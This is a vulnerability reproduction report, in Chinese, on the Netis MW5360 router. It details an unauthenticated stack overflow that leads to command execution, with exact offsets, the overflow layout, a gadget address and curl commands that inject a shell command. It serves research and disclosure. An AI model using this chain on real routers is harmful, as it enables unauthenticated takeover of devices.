# VULN-mw5360-75-rce-portfwcheck-ipaddr —— Netis MW5360 V1.0.1.7563 skk_set.cgi portFwList/ipAddr strcpy 链栈溢出到可控 $ra → system() 命令执行（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE，基址 0x400000）→ `/cgi-bin/skk_set.cgi` →
  `skk_set` 0x419790 → `loop_set` 0x4193b4 → `CGI_SET_FUNC_MAP` 0x43b2a0 第 22 项
  `portFwList`（表项 0x43b458）→ **`portfw_check` 0x418400**。
- 类型：未认证栈缓冲区溢出（CWE-121）→ 覆写已保存的 `$ra`/`$fp` 为攻击者选定的
  32 位值 → 控制流劫持 → `jal system@plt`（0x429ca0）执行攻击者命令（CWE-94）。
  这是 **VULN-mw5360-06** 的同一条溢出（`portfw_check` 里 `ipAddr` 的无界 `strcpy`
  写 0x80 字节栈缓冲区、原条目只证崩溃 7.5），本轮把它从「只到崩溃」推进到
  「可控 `$ra`/`$fp` → 命令执行」；VULN-06 的条目和结论没有改动。
  它也不是 VULN-mw5360-73：VULN-73 用的是同一函数里的**另一个**写点
  （`Base64decode` 把 `comment` 写进 `$fp+0x154` 的 0x24 字节槽，见
  0x4185c8..0x4185d4 与 0x4185dc..0x418604 的后续拼接）；本条是 `ipAddr`（以及
  `proto`/`extPort`/`intPort`）的**连续 `strcpy` 链**把 0x80 字节缓冲区
  `$fp+0x54` 溢出、只溢出一次且 `comment` 留空（空串只贡献一个 NUL）。
- 触发：未认证 `POST /cgi-bin/skk_set.cgi`
  - 第一步（把命令写进共享 MIB）：`mode_name=skk_set&time_set=1&deviceName=<cmd>`
    （oid 0x158，pMib+0x1b，65 字节字符串）；`<cmd>` 形如
    `:;echo <REPRO_NONCE>>/tmp/v75_pwn;kill -9 $PPID #`
  - 第二步（溢出）：`mode_name=skk_set&app=virtual&wl_link=0&portFwList=add&
    portFwList_set=add&ipAddr=<200B>&proto=<50B>&extPort=<20B>&intPort=<29B>&
    comment=`（四段拼接共计 299 字节，全为 `%XX` 百分号编码；不带 Cookie；
    `skk_get.cgi?...routerState` 返回 `"login_flag":"0"`）。
- 溢出与劫持细节：
  - `portfw_check` 帧 0x180：`0x418400 addiu sp,sp,-0x180`、
    `0x418404 sw ra,0x17c(sp)`、`0x418408 sw fp,0x178(sp)`、`move fp,sp`；
    缓冲区 `B = $fp+0x54`（0x80 字节槽），保存的 `$fp` 在 `$fp+0x178 = B+0x124`，
    保存的 `$ra` 在 `$fp+0x17c = B+0x128`。
  - 连续 4 次无界 `strcpy`，每次都先 `strlen(buf)` 再拼到 `buf+strlen`：
    `0x4184d0..0x4184dc`（ipAddr）、`0x4184fc..0x418520`（proto）、
    `0x418528..0x418564`（extPort）、`0x41856c..0x4185a8`（intPort）。
    四段拼成 299 字节（0x12b）后，最后一次 `strcpy` 末尾的 NUL 落在
    `B+0x12b`，正好是保存的 `$ra`（`B+0x128..B+0x12b`）的最高字节：
    `B+0x124` 起是保存的 `$fp`（4 字节，由 `intPort` 的值给出），
    `B+0x128..0x12a` 是保存的 `$ra` 低 3 字节，`B+0x12b` 是被该 NUL 清掉的
    最高字节 → `$ra = 0x00410238`。
  - `comment` 留空：`Base64decode($fp+0x154, "")`（`0x4185c8..0x4185d4`）在
    `$fp+0x154 = B+0x100` 写一个 NUL；随后 `strlen(buf)=0x12b`，
    `strcpy(B+0x12b, $fp+0x154)` 只把这个空串 NUL 写到 `B+0x12b`（即上面那个
    完成 `$ra` 的 NUL）。若 `comment` 解出超过 0x100 字节，这条 `strcpy` 的 dst
    会越过 src（`B+0x100`）且区间重叠，拷贝会自增长到崩，所以 comment 故意留空。
  - 收尾 `0x418838 move sp,fp; lw ra,0x17c(sp); lw fp,0x178(sp); addiu sp,sp,0x180;
    0x418848 jr ra` → 跳到 gadget 0x410238：
    `addiu t8,fp,0xa0; move a0,t8; jal 0x429ca0 (system@plt)`。
  - 保存的 `$fp = DEST-0xa0` → `$a0 = DEST = pMib+0x1b`（共享 MIB 的 deviceName
    字符串，来自同一未认证 skk_set）。命令串放共享 MIB 是因为 portfw_check
    栈上的字符串在 `system()` 复用的 sp 之下，会被 system 栈帧覆盖。
  - 一个容易漏掉的中间行为：四段 `strcpy` 之后、epilogue 之前，`portfw_check`
    会进一个按 MIB 条目比对的循环（0x418630..0x418828）：循环体 `memset($fp+0xd4,
    0, 0x80)` 后拼出比较串（`$fp+0xd4 = B+0x80` 起）再 `strcmp(B, 比较串)`，
    不相等就 i++ 继续。所以它在 `B+0x80..0xff` 上覆盖了我们的填充串；校准判定
    因此只检查签名前 `0x23` 字节仍是 `'A'`（`B+0x101..0x123`）而不是整段 292 字节。
  - 本次抓包运行实测：B = 0x2b2ab854，`$fp` = 0x2b47ff7b，DEST = pMib+0x1b
    = 0x2b48001b（pMib = 0x2b480000）。
- 证据（本目录）：
  - `evidence/VULN-mw5360-75-rce-portfwcheck-ipaddr.pcap` —— **106 帧**真实抓包，
    sha256 `7573ec2ddf818a96b9c726cf20538120b9d53dddcdde95e36a88abd8859b837a`，
    本次运行 nonce `RV-65c5173aacb36fbb791bb32a`（PCAP 原始字节里出现 8 次：7 个
    请求的 `X-Repro-Nonce` 头 + 1 个 `deviceName` 表单体；repro-verify 已校验）
  - `poc/vuln-mw5360-75-rce-portfwcheck-ipaddr.py` —— 独立可跑，末行
    `REPRO_VERDICT: PASS ...`
  - 本报告
- CVSS 3.1：`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8 (Critical)**
  （网络可达、不需要认证、只需要两次未认证 POST；命令以 CGI 进程身份执行）

## 2. 前置条件与边界

- 不需要任何 Cookie：`/cgi-bin/skk_set.cgi` 在出厂默认 MIB 态被 `IGD_GetCgiHandler`
  0x407900 的旁路放行（flags=1 表项；`skk_get.cgi` 返回 `"login_flag":"0"`）。
  PoC 从始至终不带 Cookie。
- 需要两次未认证请求：先用 `time_set=1&deviceName=<cmd>` 把命令写进共享 MIB
  （`deviceName` 是 65 字节字符串，oid 0x158 / pMib+0x1b；`<cmd>` 实测 63 字符，
  不截断），再发 `portFwList=add` 的溢出请求。两步都走同一未认证 skk_set 通道。
- 溢出长度是精确的 299 字节（0x12b），四段任意切分（本 PoC 切 200/50/20/29）。
  必须恰好让末尾 NUL 落在 `B+0x12b`（保存 `$ra` 的最高字节），少一字节则 `$ra`
  不是 0x00410238，多一字节 `$ra` 被完全覆盖成非代码地址。
- PoC 的校准（calibration）请求与利用（exploit）请求使用**相同的表单与 body 长度**
  （全部 payload 字节统一 `%XX` 编码，body 均为 1012 字节；内容无关），从而保证
  两次请求的 guest 栈布局一致（qemu-user 无 ASLR，B 稳定）。
- PoC 的 lab 观测手段：通过端口反查容器，用 `docker exec /hostbin/busybox` 读取
  `/proc/<pid>/mem`（8 MiB guest 栈、SysV 共享 MIB 映射）与 `/proc/<pid>/maps`，
  以校准 B 与 DEST，并用 `cat /tmp/v75_pwn` 读回标记。真机上这些观察不可用，
  但利用本身只需要那两次 POST。
- 判定不靠 HTTP 状态码：对照与触发都是 HTTP 200；判据是容器内
  `/tmp/v75_pwn` 内容 == 本次 `REPRO_NONCE`，且被利用的 CGI 进程退出、boa 仍 200。
- 只测了 `portFwList=add` 这一路；未测 `portFwList=mod` 或其它同源路径。

## 3. 复现环境

- 镜像：tag `netis-mw5360:1.0.1.7563`（`docker images` 自发现），digest
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
- 固件：厂商 `/bin/netis.cgi.mips`（rootfs 原样入镜像，未改动），sha256
  `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`；
  MIPS32-LE/uClibc，qemu-mipsel-static 11.1.2
- 容器：`docker run -itdP --name mw5360_w7c9i <镜像>`（只发布 80/tcp；
  抓包运行宿主端口 56760，`docker port` 现查）
- 抓包：宿主机 `lo0`，filter `tcp port 56760`；PoC 走 127.0.0.1 且
  `ProxyHandler({})` 禁用代理，所有请求带 `X-Repro-Nonce`

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# 0) 本机 macOS 的垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 起一个全新容器
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_w7c9i "$IMG"
PORT=$(docker port mw5360_w7c9i 80/tcp | sed 's/.*://')
# 等 GET /login.html 返回 200

# 2) 一体化抓包 + 严格验证（本次 pcap 就是这样抓到的）
cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-75-rce-portfwcheck-ipaddr.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-75-rce-portfwcheck-ipaddr \
    --iface lo0 --capture-port $PORT --max-secs 30 --json
# 末行 REPRO_VERDICT: PASS
```

手工最小复现（两步；内容见 §1）：

```bash
# 1) 未认证写入 deviceName 命令串（返回 ["SUCCESS"]）
curl -sS --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-binary 'mode_name=skk_set&time_set=1&deviceName=:;echo%20RV-xxx>/tmp/v75_pwn;kill%20-9%20$PPID%20#'
# 2) 未认证 portFwList=add，ipAddr+proto+extPort+intPort 拼成 299B：
#    A*0x124 + saved_fp(4B) + saved_ra低3B，comment 留空；saved_fp=DEST-0xa0，
#    DEST=pMib+0x1b；完整自动化见 PoC
```

## 5. 判定依据

- PCAP：106 帧，sha256 `7573ec2ddf818a96b9c726cf20538120b9d53dddcdde95e36a88abd8859b837a`，
  运行 nonce `RV-65c5173aacb36fbb791bb32a`（PCAP 原始字节中 8 处：7 个 HTTP 请求
  的头里带 `X-Repro-Nonce`，1 处在 `deviceName` 表单体里；`repro-verify.sh` 的
  nonce 校验通过）。
- 请求序列：`GET /login.html` → `GET skk_get.cgi?app=routerState`（login_flag=0）→
  对照 `portFwList=add`（短字段，ipAddr=1.2.3.4、proto=1、extPort=80、intPort=80、
  comment=base64("ok")）→ `time_set=1&deviceName=<cmd>` → 校准 `portFwList=add`
  （299B spin payload，`$ra=0x416534`、`$fp=0x11111111`）→ 利用 `portFwList=add`
  （299B exploit payload，`$ra=0x410238`、`$fp=DEST-0xa0`）→ `GET /login.html`。
- 关键响应字节：
  - 对照：HTTP 200 `["SUCCESS"]`
  - deviceName 写：HTTP 200 `["SUCCESS"]`
  - 利用请求：HTTP 200 空 body（CGI 被 `kill -9 $PPID` 杀掉）
- 静态依据：`portfw_check` 0x418400（帧 0x180、`sw ra,0x17c(sp)`、`sw fp,0x178(sp)`、
  `B=$fp+0x54`、四次 strcpy 点 0x4184dc / 0x418520 / 0x418564 / 0x4185a8、
  epilogue 0x418848 `jr ra`）；gadget 0x410238（`addiu t8,fp,0xa0; move a0,t8;
  jal 0x429ca0`）；`system@plt` 0x429ca0（GOT 项 0x43a664）；deviceName oid 0x158 /
  pMib+0x1b（size 65，type 2）。
- 校准实测（本次运行）：spun CGI（pid 73）的 8 MiB 栈里 SIG
  `11 11 11 11 34 65 41 00` 出现一次（dump 偏移 0x7ff988 附近）→ B=0x2b2ab854；
  `/proc/<pid>/maps` 的 SYSV 映射 0x2b480000-0x2b48b000 在偏移 0x1b 处含 `<cmd>`
  → DEST=0x2b48001b。
- 利用实测：saved `$fp`=0x2b47ff7b（=DEST-0xa0），saved `$ra`=0x410238；
  容器内 `/tmp/v75_pwn` 内容 == `RV-65c5173aacb36fbb791bb32a`；
  被利用的 skk_set.cgi 进程消失（SIGKILL），boa 仍 `GET /login.html` 200。

## 6. 对照表

| 步骤 | 输入 | 观察 | 结论 |
|---|---|---|---|
| 基线 | `GET /login.html` | HTTP 200 | boa 正常 |
| 未认证 | `GET skk_get.cgi?...routerState` | `login_flag=0` | 未登录可达 |
| 对照 | `portFwList=add`，短字段 + comment=base64("ok") | HTTP 200 `["SUCCESS"]`；标记文件不存在 | 正常长度不触发 |
| 前置 | `time_set=1&deviceName=<cmd>` | HTTP 200 `["SUCCESS"]`；pMib+0x1b 含 cmd | 命令就位共享 MIB |
| 校准 | 299B（`$ra=0x416534` `$fp=0x11111111`，comment 空） | CGI 自旋；栈里找到 SIG 与 B；MIB 0x1b 含 cmd | 布局/地址确认 |
| 利用 | 299B（`$ra=0x410238` `$fp=DEST-0xa0`，comment 空） | `/tmp/v75_pwn` == nonce；CGI 消失；boa 200 | RCE |

## 7. 没测 / 边界

- 只在本 Docker lab（qemu-mipsel-static 11.1.2，无 ASLR）上验证；未测真实设备。
- PoC 依赖 `docker exec` 读 `/proc/<pid>/mem` 的 lab 观测与校准（B、DEST 动态测得）；
  真机上无法做这些观测，但两次 POST 的利用链本身不依赖容器。
- 地址（B、pMib）是 qemu-user 下的稳定值（本次抓包运行 B=0x2b2ab854，
  pMib=0x2b480000），PoC 每次现场校准而不硬编码。
- 命令长度受 deviceName 65 字节限制（本 PoC 的 cmd 为 63 字符，含 27 字符 nonce），
  若 nonce 超过 28 字符会超出限制并被 PoC 拒绝。
- 溢出必须 299 字节且 comment 字段必须为空串：解出非空且长度 >0x100 的 comment 会
  触发 `strcpy(B+strlen, B+0x100)` 的 dst>src 重叠自增长（崩），PoC 不依赖这条路径。
- `time_set=1` 的请求还会触发 `/bin/script/time.sh`（lab 的 binfmt 限制使该脚本
  报 exec-format 错，属 lab 环境现象，与本条无关）。
- 未穷举 `portFwList=mod` 或其它调用 `portfw_check` 的路径；未测 `comment` 非空
  但长度 ≤0x100 的组合。

## 8. 参考

- VULN-mw5360-06-stkof-portfwcheck-ipaddr（同一 `strcpy` 链溢出，仅崩溃 7.5）
- VULN-mw5360-73-rce-portfwcheck-comment（同一 `portfw_check` 里的另一条溢出：
  `Base64decode` 写 `$fp+0x154` 的 0x24 字节槽 → RCE）
- VULN-mw5360-22-stkof-portfwcheck-comment（VULN-73 的崩溃版原条目）
- VULN-mw5360-36-cmdinj-devicename-hostname（deviceName 在 cscripts 的注入 sink）
- VULN-mw5360-49 / 70 / 71 / 72 / 74（同类溢出 → 可控 $ra → system() 的前几条）
